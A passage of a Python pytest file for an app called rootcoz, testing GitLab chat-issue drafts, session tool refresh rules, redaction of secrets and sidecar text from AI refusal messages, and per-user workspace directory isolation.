                    "confirmation_id": draft["confirmation_id"],
                    "confirmation_code": draft["confirmation_code"],
                },
                headers=headers,
            )
            assert ok_create.status_code == 201, ok_create.text
            assert ok_create.json()["url"] == f"{gitlab_b}/team/tests/-/issues/12"

    @pytest.mark.parametrize(
        "raw_body",
        [
            pytest.param(b"\xff\xfe", id="invalid-utf8"),
            pytest.param(b"{malformed-json", id="malformed-json"),
        ],
    )
    async def test_gitlab_chat_issue_unreadable_2xx_returns_502_and_spends_draft(
        self, test_client, raw_body: bytes
    ):
        """Undecodable/malformed 201 reply answers 502 with duplicate warning and keeps draft spent."""
        headers = await self._user(f"gl-chat-unreadable-{len(raw_body)}", role="admin")
        body = {
            "target": "gitlab",
            "title": "Flaky test",
            "body": "Failure details",
            "repo": "team/tests",
        }
        fake_client = AsyncMock()
        fake_client.__aenter__.return_value = fake_client
        fake_client.__aexit__.return_value = False
        fake_client.post.return_value = httpx.Response(
            201,
            content=raw_body,
            request=httpx.Request(
                "POST",
                f"{self._GITLAB_URL}/api/v4/projects/team%2Ftests/issues",
            ),
        )
        with (
            self._gitlab_env(
                TESTS_REPO_URL=f"{self._GITLAB_URL}/team/tests",
            ),
            patch("rootcoz.gitlab.httpx.AsyncClient", return_value=fake_client),
        ):
            prop = test_client.post(
                "/api/chat-issue/propose", json=body, headers=headers
            )
            assert prop.status_code == 201, prop.text
            draft = prop.json()
            confirm_payload = {
                **body,
                "confirmation_id": draft["confirmation_id"],
                "confirmation_code": draft["confirmation_code"],
            }
            resp = test_client.post(
                "/api/chat-issue", json=confirm_payload, headers=headers
            )
            assert resp.status_code == 502, resp.text
            assert "may already be filed" in resp.json()["detail"]
            assert fake_client.post.await_count == 1

            # Draft stays spent: replaying the same confirmation must fail with 400 and never re-POST.
            retry = test_client.post(
                "/api/chat-issue", json=confirm_payload, headers=headers
            )
            assert retry.status_code == 400, retry.text
            assert fake_client.post.await_count == 1


class TestChatSessionToolRefreshAndFingerprint:
    """Resumed sidecar sessions keep creation-time tools and rebuild on fingerprint change."""

    _GITHUB_TOOL: ClassVar[dict[str, Any]] = {
        "name": "create_github_issue",
        "description": "file an issue",
    }
    _GRAPH_TOOL: ClassVar[dict[str, Any]] = {
        "name": "graft_find_code",
        "description": "search the graph",
    }

    @pytest.mark.parametrize(
        ("sid", "remembered", "current", "expected"),
        [
            (None, None, ("github",), None),
            ("sid-same", ("github",), ("github",), "sid-same"),
            ("sid-new", ("github",), ("github", "jira"), None),
            ("sid-gone", ("github", "jira"), ("github",), None),
            # Inconclusive graph peek keeps session; tracker change during peek still rebuilds.
            ("sid-peek", ("github", "code-graph"), ("github",), "sid-peek"),
            ("sid-peek-trk", ("github", "code-graph"), ("github", "jira"), None),
        ],
    )
    def test_enable_tools_for_session_refresh_rules(
        self, sid, remembered, current, expected
    ):
        from rootcoz import main as main_mod

        if sid and remembered is not None:
            main_mod._remember_chat_session_tools(sid, remembered)
        assert main_mod._enable_tools_for_session(sid, current) == expected
        # A failed rebuild keeps the stale targets known so retries still rebuild (#416).
        if sid and remembered is not None and expected is None:
            assert main_mod._chat_session_tracker_targets[sid] == remembered
            assert main_mod._enable_tools_for_session(sid, current) is None

    def test_tool_fingerprint_and_unknown_session_adoption(self):
        from rootcoz import main as main_mod

        fp = main_mod._chat_tool_fingerprint
        assert fp(("github",), [self._GITHUB_TOOL]) == ("github",)
        assert fp((), []) == ()
        before = fp(("github",), [self._GITHUB_TOOL])
        after = fp(("github",), [self._GITHUB_TOOL, self._GRAPH_TOOL])
        assert after == ("github", "code-graph")
        assert fp(("github", "jira"), [self._GRAPH_TOOL]) != after
        main_mod._remember_chat_session_tools("sid-graph-gain", before)
        assert main_mod._enable_tools_for_session("sid-graph-gain", after) is None
        # Unknown session is adopted on first seen targets, then rebuilt on change.
        assert (
            main_mod._enable_tools_for_session("sid-unknown-adopt", ("github",))
            == "sid-unknown-adopt"
        )
        assert (
            main_mod._enable_tools_for_session("sid-unknown-adopt", ("github", "jira"))
            is None
        )


# -- One refusal table, three surfaces (#423) ------------------------------

_LIMITS_LITERAL = (
    "Model metadata missing reliable input/output token limits for unknown model. "
    "Declare the model in the agent-dir models.json with contextWindow and maxTokens "
    "to use it with a session API key."
)
_LIMITS_SENTENCE = f"AI session refused: {_LIMITS_LITERAL}"
_MODEL_LITERAL = "Invalid model for session API key: [REDACTED]"
_PROVIDER_LITERAL = "Selected provider does not support session API key authentication"
_NEUTRAL_401 = (
    "AI session refused: the provider rejected the AI credential for openai/undeclared."
    " Check that the credential is valid for that provider, or ask an administrator to"
    " verify the provider key on the server."
)
_BANNED_WORDS = ("your own", "re-enter", "your", "the server's", "rotate")


def _generic_sentence(status: int) -> str:
    return (
        f"AI session refused: the session could not be created for openai/undeclared"
        f" (sidecar HTTP {status}). Ask an administrator to check the server log for the"
        " sidecar's reason."
    )


def _chat_init_request():
    return SimpleNamespace(
        state=principal_state(username="alice", is_admin=True, role="admin")
    )


async def _refused_init(
    install_start_rig, refusing_sidecar, *, status_code, json_body=None, raw_text=""
):
    """Drive POST /api/chat/{job}/init with a sidecar that refuses."""
    from rootcoz import main

    client = refusing_sidecar(status_code, json_body=json_body, raw_text=raw_text)
    await install_start_rig(
        credential_source="server", client=client, job_id="refusal-job", admin=False
    )
    response = await main.init_chat(
        "refusal-job",
        _chat_init_request(),
        ChatInitRequest(ai_provider="openai", ai_model="undeclared"),
    )
    assert response["ready"] is False
    entry = main._chat_prep_tasks.get("refusal-job:alice")
    if entry is not None:
        await asyncio.gather(entry.task, return_exceptions=True)
    rows = [
        m
        for m in await storage.get_chat_messages("refusal-job", username="alice")
        if m["status"] == "failed"
    ]
    assert len(rows) == 1, rows
    return rows[0]["content"]


@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("status_code", "json_body", "raw_text", "expected"),
    [
        (400, {"error": _MODEL_LITERAL}, "", f"AI session refused: {_MODEL_LITERAL}"),
        (
            400,
            {"error": _PROVIDER_LITERAL},
            "",
            f"AI session refused: {_PROVIDER_LITERAL}",
        ),
        (401, None, "upstream rejected the key", _NEUTRAL_401),
        (403, None, "upstream rejected the key", _NEUTRAL_401),
        (418, None, "upstream is a teapot", _generic_sentence(418)),
    ],
)
async def test_refused_init_maps_status_and_whitelisted_literals(
    install_start_rig,
    refusing_sidecar,
    refusal_secret_key,
    status_code,
    json_body,
    raw_text,
    expected,
):
    """Whitelisted literals are forwarded verbatim; 401/403 are source-neutral; other 4xx generic."""
    body = f"{raw_text} {refusal_secret_key} Model metadata missing" if raw_text else ""
    refusal = await _refused_init(
        install_start_rig,
        refusing_sidecar,
        status_code=status_code,
        json_body=json_body,
        raw_text=body,
    )
    assert refusal == expected
    assert refusal_secret_key not in refusal
    assert "models.json" not in refusal
    if raw_text:
        assert "Model metadata missing" not in refusal
        assert "upstream" not in refusal
        for banned in _BANNED_WORDS:
            assert banned not in refusal


@pytest.mark.parametrize(
    ("fixture_text", "expected"),
    [
        (
            (
                "Sidecar session creation failed (HTTP 401): rejected sk-fake Model"
                " metadata missing"
            ),
            _NEUTRAL_401,
        ),
        (
            f"Sidecar session creation failed (HTTP 400): {_LIMITS_LITERAL}",
            _LIMITS_SENTENCE,
        ),
        (
            "Client error '401 Unauthorized' for url 'http://127.0.0.1:9100/sessions'",
            _NEUTRAL_401,
        ),
        (
            "Client error '400 Bad Request' for url 'http://127.0.0.1:9100/sessions'",
            _generic_sentence(400),
        ),
        (_LIMITS_SENTENCE, _LIMITS_SENTENCE),
    ],
)
def test_refusal_mappers_agree_and_strip_raw_text(fixture_text, expected):
    """Start-time and send-time mappers produce identical source-neutral bytes."""
    from rootcoz import ai_client

    send = ai_client.format_chat_ai_user_error(
        fixture_text, is_admin=False, ai_provider="openai", ai_model="undeclared"
    )
    assert send == expected
    assert "Sidecar session creation failed" not in send
    assert "sk-fake" not in send
    assert "/sessions" not in send
    for banned in _BANNED_WORDS:
        assert banned not in send
    if not fixture_text.startswith(ai_client.SESSION_REFUSAL_MARKER):
        start = ai_client._session_refusal(
            *ai_client._sidecar_failure_parts(text=fixture_text),
            "openai",
            "undeclared",
        )
        assert start == expected


@pytest.mark.asyncio
async def test_send_time_sentence_is_byte_equal_to_the_refusal_message(
    install_start_rig, refusing_sidecar, test_client, temp_db_path
):
    """The same cause carries identical bytes across send DB row, mapper, and init row."""
    from rootcoz import ai_client

    library_text = f"Sidecar session creation failed (HTTP 400): {_LIMITS_LITERAL}"
    await _save_job(temp_db_path, "refusal-send-job")
    await _start_chat(test_client, "refusal-send-job")
    with patch("rootcoz.engine.chat.chat_with_ai", new_callable=AsyncMock) as mock_chat:
        mock_chat.return_value = (False, library_text, None)
        response = test_client.post(
            "/api/chat/refusal-send-job",
            json={"message": "hello", "ai_provider": "claude", "ai_model": "sonnet-4"},
        )
    assert response.status_code == 202
    history = test_client.get("/api/chat/refusal-send-job").json()
    assistant = [m for m in history["messages"] if m["role"] == "assistant"]
    assert assistant[-1]["status"] == "failed"
    assert assistant[-1]["content"] == f"Error: {_LIMITS_SENTENCE}"
    assert (
        ai_client.format_chat_ai_user_error(
            library_text, is_admin=False, ai_provider="openai", ai_model="undeclared"
        )
        == _LIMITS_SENTENCE
    )
    assert (
        await _refused_init(
            install_start_rig,
            refusing_sidecar,
            status_code=400,
            json_body={"error": _LIMITS_LITERAL},
        )
        == _LIMITS_SENTENCE
    )


def test_own_sentences_and_recovery_messages_roundtrip_intact():
    """Built refusal sentences, recovery messages, and arbitrary catalog ids survive mapping."""
    from rootcoz import ai_client

    built_401 = ai_client._session_refusal(401, "rejected", "openai", "undeclared")
    assert (
        ai_client.format_chat_ai_user_error(
            built_401, ai_provider="openai", ai_model="undeclared"
        )
        == built_401
    )

    async def _fail(**_k):
        return AIResult(success=False, text=built_401, error=built_401)

    res = asyncio.run(
        ai_client._call_with_safe_error(
            _fail, ai_provider="openai", ai_model="undeclared"
        )
    )
    assert res.text == built_401 and "HTTP None" not in res.text

    recovery = (
        "AI session unavailable",
        "Chat credential unavailable; Start a new chat",
        "Server provider access requires an administrator grant",
    )
    for msg in recovery:
        assert (
            ai_client.format_chat_ai_user_error(
                msg, ai_provider="openai", ai_model="gpt-5"
            )
            == msg
        )

    provider, model = "my provider/inner", "the team's model/v2"

    async def _sel():
        return {provider.lower()}, set()

    with (
        patch.object(ai_client, "_load_server_pool_selection", _sel),
        pytest.raises(ai_client.ExcludedServerModelError) as exc_desel,
    ):
        asyncio.run(ai_client.require_selected_server_pair(provider, model))
    with pytest.raises(ai_client.InactiveServerProviderError) as exc_inact:
        ai_client._raise_inactive_server_provider(provider)
    for s in (
        str(exc_inact.value),
        str(exc_desel.value),
        ai_client._session_refusal(401, "rejected", provider, model),
    ):
        assert ai_client.format_chat_ai_user_error(s) == s


def test_a_sidecar_body_wearing_the_marker_is_never_forwarded():
    """Only a whole sentence rootcoz built is trusted as a refusal.

    ``_prompt_safely`` puts a non-200 body into ``AIResult.text`` verbatim, so a
    body that merely starts with the marker must not be forwarded to a chat user
    or skip keyed redaction.
    """
    from rootcoz import ai_client

    body = (
        "AI session refused: provider echoed the key sk-live-EXAMPLE-1234 and its"
        " whole upstream payload"
    )
    assert not ai_client._is_own_refusal_sentence(body)
    # Wearing our exact wording is not enough either: the variable slots hold a
    # pair and a status, so free text parked in one is still a body.
    dressed = (
        ai_client._REFUSAL_TEMPLATES[1]
        .template.replace(
            "$pair", "the key sk-live-EXAMPLE-1234 from the upstream payload"
        )
        .replace("$status", "500")
    )
    assert not ai_client._is_own_refusal_sentence(dressed)

    mapped = ai_client.format_chat_ai_user_error(
        body, is_admin=True, ai_provider="openai", ai_model="undeclared"
    )
    assert "sk-live-EXAMPLE-1234" not in mapped
    assert mapped.startswith(ai_client.SESSION_REFUSAL_MARKER)

    async def _failing_call(**_kwargs):
        return AIResult(success=False, text=body, error=body)

    result = asyncio.run(
        ai_client._call_with_safe_error(
            _failing_call, ai_provider="openai", ai_model="undeclared"
        )
    )
    assert "sk-live-EXAMPLE-1234" not in result.text
    assert result.text.startswith(ai_client.SESSION_REFUSAL_MARKER)
    assert "None" not in result.text and "None" not in mapped

    assert "sk-live-EXAMPLE-1234" not in ai_client.format_chat_ai_user_error(
        dressed, is_admin=True, ai_provider="openai", ai_model="undeclared"
    )


def test_a_body_wearing_a_rootcoz_prefix_is_replaced():
    """Only the whole sentence rootcoz raised is forwarded, never the prefix.

    ``_is_rootcoz_actionable_error`` used to accept any text *starting* with
    ``Model '`` or ``Server credentials for provider '``, so a sidecar body
    wearing that prefix was returned verbatim to a chat user.
    """
    from rootcoz import ai_client

    deactivated = (
        "Server credentials for provider 'openai' are deactivated by the"
        " administrator (active_server_providers)"
    )
    deselected = (
        "Model 'gpt-5' is excluded from server credentials for provider 'openai'"
        " by the administrator's model selection"
    )
    bodies = (
        f"{deactivated} — upstream payload: sk-live-EXAMPLE-1234",
        f"{deselected}; see /srv/agent/models.json with key sk-live-EXAMPLE-1234",
        # The slot is a provider/model id: free text parked in it is a body.
        (
            "Server credentials for provider 'the key sk-live-EXAMPLE-1234 from the"
            " upstream payload' are deactivated by the administrator"
            " (active_server_providers)"
        ),
        # A secret without spaces fits the slot, so the wording proves nothing.
        deactivated.replace("openai", "sk-live-EXAMPLE-1234"),
        deselected.replace("gpt-5", "sk-live-EXAMPLE-1234"),
    )
    for body in bodies:
        assert not ai_client._is_rootcoz_actionable_error(body), body
        mapped = ai_client.format_chat_ai_user_error(
            body, is_admin=True, ai_provider="openai", ai_model="gpt-5"
        )
        assert "sk-live-EXAMPLE-1234" not in mapped, body
        assert mapped == "AI call failed. Please try again.", body


@pytest.mark.parametrize("template", range(3))
def test_a_refusal_copied_by_a_body_is_never_forwarded(template):
    """A secret without spaces fits a pair slot, so the wording proves nothing."""
    from rootcoz import ai_client

    body = ai_client._REFUSAL_TEMPLATES[template].substitute(
        pair="openai/sk-live-EXAMPLE-1234", status="400", level="low", cap="off"
    )

    async def _failing_call(**_kwargs):
        return AIResult(success=False, text=body, error=body)

    result = asyncio.run(
        ai_client._call_with_safe_error(
            _failing_call, ai_provider="openai", ai_model="model"
        )
    )
    mapped = ai_client.format_chat_ai_user_error(
        body, is_admin=True, ai_provider="openai", ai_model="model"
    )
    for shown in (result.text, result.error, mapped):
        assert "sk-live-EXAMPLE-1234" not in shown
        assert shown.startswith(ai_client.SESSION_REFUSAL_MARKER)


def test_a_body_copying_our_wording_is_never_ours():
    """Registration is what makes a sentence ours — a copy was never built."""
    from rootcoz import ai_client

    hostile = (
        "Server credentials for provider 'upstream said sk-live-EXAMPLE-1234 and"
        " its whole payload' are deactivated by the administrator"
        " (active_server_providers)"
    )
    assert not ai_client._is_rootcoz_actionable_error(hostile)
    assert not ai_client._is_own_refusal_sentence(hostile)
    mapped = ai_client.format_chat_ai_user_error(hostile, is_admin=True)
    assert mapped == "AI call failed. Please try again."
    assert "sk-live-EXAMPLE-1234" not in mapped


def test_non_creation_and_unadmitted_errors_stay_retryable_and_never_echoed():
    """Transient 4xx, prompt 4xx, token-limits substrings, and unadmitted texts never echo or misclassify."""
    import httpx

    from rootcoz import ai_client
    from rootcoz.engine import core

    assert ai_client._TRANSIENT_SESSION_STATUSES == frozenset({408, 425, 429})
    req = httpx.Request("POST", "http://127.0.0.1:9100/sessions")
    for status in (408, 425, 429):
        exc = httpx.HTTPStatusError(
            "slow",
            request=req,
            response=httpx.Response(status, request=req, text="slow"),
        )
        assert ai_client._session_refusal_for(exc, "openai", "undeclared") is None
    for status in (400, 401, 403, 404, 409, 422):
        exc = httpx.HTTPStatusError(
            "no", request=req, response=httpx.Response(status, request=req, text="no")
        )
        refusal = ai_client._session_refusal_for(exc, "openai", "undeclared")
        assert isinstance(refusal, ai_client.SessionCreationRefused)
        assert str(refusal).startswith(f"{ai_client.SESSION_REFUSAL_MARKER}: ")

    prompt_text = (
        "Client error '400 Bad Request' for url"
        " 'http://127.0.0.1:9100/sessions/abc/prompt'\nbody: maximum token limits exceeded"
    )

    async def _failing_call(**_kwargs):
        return AIResult(success=False, text=prompt_text, error=prompt_text)

    assert (
        asyncio.run(
            ai_client._call_with_safe_error(
                _failing_call, ai_provider="openai", ai_model="undeclared"
            )
        ).text
        == prompt_text
    )

    unadmitted = (
        prompt_text,
        "Client error '429 Too Many Requests' for url 'http://127.0.0.1:9100/sessions'",
        "Sidecar session creation failed (HTTP 429): slow down",
        "gateway: maximum token limits exceeded",
        "Sidecar API key model discovery failed (HTTP 500)",
        "Sidecar unhealthy (HTTP 503)",
        "Sidecar unhealthy (HTTP 400)",
        "Upstream gateway replied (HTTP 429) try later",
        "prompt rejected by upstream (HTTP 400)",
        "prompt rejected by upstream",
    )
    for item in unadmitted:
        assert ai_client._is_refusal_text(item) is False, item
        assert not any(
            marker in item.casefold() for marker in core._NON_RETRYABLE_AI_ERRORS
        ), item
        answer = ai_client.format_chat_ai_user_error(
            item, ai_provider="openai", ai_model="undeclared"
        )
        assert answer == "AI call failed. Please try again.", item

    assert "models.json" not in ai_client._session_refusal(
        400, "gateway: maximum token limits exceeded", "openai", "undeclared"
    )
    wrapped = f"wrapper: Sidecar session creation failed (HTTP 400): {_LIMITS_LITERAL}"
    assert ai_client._is_refusal_text(wrapped) is True
    assert ai_client.format_chat_ai_user_error(
        wrapped, ai_provider="openai", ai_model="undeclared"
    ) == _generic_sentence(400)


@pytest.mark.asyncio
async def test_own_sentence_registry_bounded_and_transcript_id_preserved():
    """Registry stays bounded and mapped refusal keeps transcript_session_id."""
    from rootcoz import ai_client

    for index in range(ai_client._OWN_SENTENCE_REGISTRY_MAX + 50):
        ai_client._session_refusal(500, "boom", f"p{index}", "m")
    assert len(ai_client._own_sentences) == ai_client._OWN_SENTENCE_REGISTRY_MAX

    async def _failing_call(**_kwargs):
        result = AIResult(
            success=False,
            text=(
                "Client error '400 Bad Request' for url"
                " 'http://127.0.0.1:9100/sessions'"
            ),
            error="bad request",
            session_id="old",
        )
        result.transcript_session_id = "11111111-2222-3333-4444-555555555555"
        return result

    mapped = await ai_client._call_with_safe_error(
        _failing_call, ai_provider="openai", ai_model="undeclared"
    )
    assert mapped.text.startswith(ai_client.SESSION_REFUSAL_MARKER)
    assert (
        getattr(mapped, "transcript_session_id", None)
        == "11111111-2222-3333-4444-555555555555"
    )


# ---------------------------------------------------------------------------
# #569: error-bearing HTTP 200 turns and lost-session rebuilds
# ---------------------------------------------------------------------------


def _chat_sidecar(handler):
    import httpx
    from pi_sidecar_client import SidecarClient

    requests: list[Any] = []

    def _handle(request: httpx.Request) -> httpx.Response:
        requests.append(request)
        return handler(request)

    client = SidecarClient(base_url="http://sidecar.invalid")
    client._client = httpx.AsyncClient(
        base_url="http://sidecar.invalid", transport=httpx.MockTransport(_handle)
    )
    return client, requests


async def _chat_turn(monkeypatch, tmp_path, handler, session_id=None):
    from rootcoz import ai_catalog, ai_client
    from rootcoz.engine import chat

    monkeypatch.setattr(storage, "DB_PATH", tmp_path / "chat569.db")
    await storage.init_db()
    await storage.create_admin_user("alice")
    await storage.update_user_ai_credential("alice", "openai", "user-chat-key")
    client, requests = _chat_sidecar(handler)

    monkeypatch.setattr(ai_client, "get_sidecar_client", lambda: client)
    monkeypatch.setattr(
        ai_catalog,
        "resolve_ai_selection",
        AsyncMock(return_value=ai_catalog.ResolvedAiSelection("openai", "m", "user")),
    )
    monkeypatch.setattr(
        ai_client, "session_key", AsyncMock(return_value="user-chat-key")
    )
    monkeypatch.setattr(chat, "call_ai", _real_call_ai_for_turns)
    if session_id is not None:
        await storage.save_ai_session_source(session_id, "alice", "openai", "user")
    user = ai_client.ai_username.set("alice")
    warnings: list[str] = []
    try:
        outcome = await chat._chat_with_ai_impl(
            message="hi",
            history=[],
            ai_provider="openai",
            ai_model="m",
            build_prompt_fn=lambda: "prompt",
            repo_path=tmp_path,
            session_id=session_id,
            on_warning=warnings.append,
        )
    finally:
        ai_client.ai_username.reset(user)
        await client.close()
    return outcome, requests, warnings


@pytest.mark.asyncio
@pytest.mark.parametrize(
    (
        "prompt_payload",
        "expected_success",
        "expected_text",
        "expected_session",
        "expected_warnings",
        "expected_methods",
    ),
    [
        (
            {"text": "complete reply", "error": "503 Service Unavailable"},
            True,
            "complete reply",
            "s-chat",
            ["Transient AI provider error during completed turn"],
            ["POST", "POST"],
        ),
        (
            {"text": "", "error": "Incorrect API key provided"},
            False,
            "openai authentication failed. Check your API key in Profile Settings.",
            None,
            [],
            ["POST", "POST", "DELETE"],
        ),
        (
            {
                "text": "complete reply",
                "error": "503 Service Unavailable",
                "stop_reason": "stop",
            },
            True,
            "complete reply",
            "s-chat",
            ["Transient AI provider error during completed turn"],
            ["POST", "POST"],
        ),
        (
            {"text": ""},
            False,
            ai_client.EMPTY_CHAT_ANSWER_ERROR,
            "s-chat",
            [],
            ["POST", "POST"],
        ),
        (
            {"text": " \n", "stop_reason": "stop"},
            False,
            ai_client.EMPTY_CHAT_ANSWER_ERROR,
            "s-chat",
            [],
            ["POST", "POST"],
        ),
    ],
)
async def test_chat_turn_error_bearing_and_stop_reason_outcomes(
    monkeypatch,
    tmp_path,
    caplog,
    prompt_payload,
    expected_success,
    expected_text,
    expected_session,
    expected_warnings,
    expected_methods,
):
    """A turn is an answer only with text: errors then warn, and an empty turn fails."""
    from rootcoz import ai_client

    def handle(request):
        import httpx

        if request.url.path == "/sessions":
            return httpx.Response(200, json={"session_id": "s-chat"})
        if request.url.path.endswith("/prompt"):
            return httpx.Response(200, json=prompt_payload)
        return httpx.Response(204)

    with capture_main_logs(caplog, logging.WARNING, "rootcoz.engine.chat"):
        (success, text, session_id), requests, warnings = await _chat_turn(
            monkeypatch, tmp_path, handle
        )
    assert success is expected_success
    if expected_success:
        assert text == expected_text
    else:
        # A user-keyed failure never echoes the provider body: the fixed auth signal
        # flows through format_chat_ai_user_error into the user-visible chat sentence.
        assert "Incorrect API key" not in text
        assert (
            ai_client.format_chat_ai_user_error(
                text,
                is_admin=False,
                ai_provider="openai",
                ai_model="m",
                credential_source="user",
            )
            == expected_text
        )
    assert session_id == expected_session
    assert warnings == expected_warnings
    assert [r.method for r in requests] == expected_methods
    if expected_warnings:
        assert "AI turn completed with a warning" in caplog.text


@pytest.mark.asyncio
async def test_chat_lost_session_still_rebuilds(monkeypatch, tmp_path):
    """The lost-session signal survives the unusable-turn decision."""
    prompts = 0

    def handle(request):
        import httpx

        nonlocal prompts
        if request.url.path == "/sessions":
            return httpx.Response(200, json={"session_id": "s-rebuilt"})
        if request.url.path.endswith("/prompt"):
            prompts += 1
            if prompts == 1:
                return httpx.Response(
                    200, json={"text": "Checking...", "error": "Session abc not found"}
                )
            return httpx.Response(200, json={"text": "rebuilt reply"})
        return httpx.Response(204)

    (success, text, session_id), requests, _warnings = await _chat_turn(
        monkeypatch, tmp_path, handle, session_id="lost-session"
    )
    assert success is True
    assert text == "rebuilt reply"
    assert session_id == "s-rebuilt"
    assert [r.url.path for r in requests if r.url.path == "/sessions"]


@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("ok_flag", "resp_text", "resp_err", "level", "expected_log"),
    [
        pytest.param(
            True,
            "Done.",
            None,
            logging.INFO,
            "AI turn completed (provider=enmaas, model=m-chat, elapsed=",
            id="success",
        ),
        pytest.param(
            False,
            "504 Gateway Time-out",
            "504 Gateway Time-out",
            logging.ERROR,
            "AI call failed (provider=enmaas, model=m-chat, elapsed=",
            id="failure",
        ),
    ],
)
async def test_chat_turn_logs_provider_model_and_elapsed(
    monkeypatch, caplog, ok_flag, resp_text, resp_err, level, expected_log
):
    """Engine logs carry provider, model, and elapsed time on both success and failure."""
    from rootcoz.engine import chat

    async def fake_call_ai(_prompt, **_kwargs):
        return SimpleNamespace(
            success=ok_flag,
            text=resp_text,
            error=resp_err,
            session_id="s-ok" if ok_flag else None,
            status_code=200 if ok_flag else 504,
            credential_source="server",
            record_usage=AsyncMock(return_value=None),
        )

    monkeypatch.setattr(chat, "call_ai", fake_call_ai)
    with capture_main_logs(caplog, level, "rootcoz.engine.chat"):
        ok, text, sid = await chat.chat_with_ai(
            job_id="job-log",
            job_name="suite",
            build_number="1",
            message="hi",
            history=[],
            ai_provider="enmaas",
            ai_model="m-chat",
            session_id="s-ok",
        )
    assert ok is ok_flag
    assert text == resp_text
    assert sid == ("s-ok" if ok_flag else None)
    assert expected_log in caplog.text
    if not ok_flag:
        assert "504 Gateway Time-out" in caplog.text


class TestUserDirectoryIsolationIssue607:
    """Issue #607: per-user chat workspace and admin artifacts dirs cannot collide."""

    def test_chat_workspace_collision_free_and_case_normalized(self):
        from rootcoz.engine.chat import get_chat_workspace
        from rootcoz.temp_paths import user_dir_key

        job_id = "22222222-2222-4222-8222-222222222222"
        ws_underscore = get_chat_workspace(job_id, "alice_1")
        ws_dots = get_chat_workspace(job_id, "alice..1")
        ws_upper = get_chat_workspace(job_id, "ALICE_1")
        ws_job_level = get_chat_workspace(job_id)

        assert ws_underscore != ws_dots
        assert ws_underscore == ws_upper
        assert ws_underscore.name == user_dir_key("alice_1")
        assert ws_underscore.parent == ws_job_level
        assert ws_job_level.name.endswith(job_id)

    def test_admin_artifacts_dir_collision_free_and_case_normalized(self):
        from rootcoz import main as main_mod
        from rootcoz.temp_paths import user_dir_key

        dir_underscore = main_mod._get_admin_artifacts_dir("alice_1")
        dir_dots = main_mod._get_admin_artifacts_dir("alice..1")
        dir_upper = main_mod._get_admin_artifacts_dir("ALICE_1")

        assert dir_underscore != dir_dots
        assert dir_underscore == dir_upper
        assert dir_underscore.name == user_dir_key("alice_1")
        assert dir_underscore.parent == main_mod._ADMIN_ARTIFACTS_BASE


class TestAnalysisHttpToolsReadOnly:
    """Issue #696: analysis_http_tools(..., include_classify=False) exposes only read-only GET tools."""

    def test_include_classify_false_returns_four_readonly_get_tools(self) -> None:
        from rootcoz.engine.chat import analysis_http_tools

        readonly_tools = analysis_http_tools(
            server_url="http://127.0.0.1:8000",
            job_id="job-696",
            auth_header="Bearer test-token",
            include_classify=False,
        )
        names = [t["name"] for t in readonly_tools]
        assert names == [
            "get_failure_history",
            "search_error_signature",
            "get_classification_history",
            "get_job_history_stats",
        ]
        assert "classify_test_pattern" not in names
        assert all(t["http"]["method"] == "GET" for t in readonly_tools)

        full_tools = analysis_http_tools(
            server_url="http://127.0.0.1:8000",
            job_id="job-696",
            auth_header="Bearer test-token",
            include_classify=True,
        )
        full_names = [t["name"] for t in full_tools]
        assert len(full_tools) == 5
        assert "classify_test_pattern" in full_names
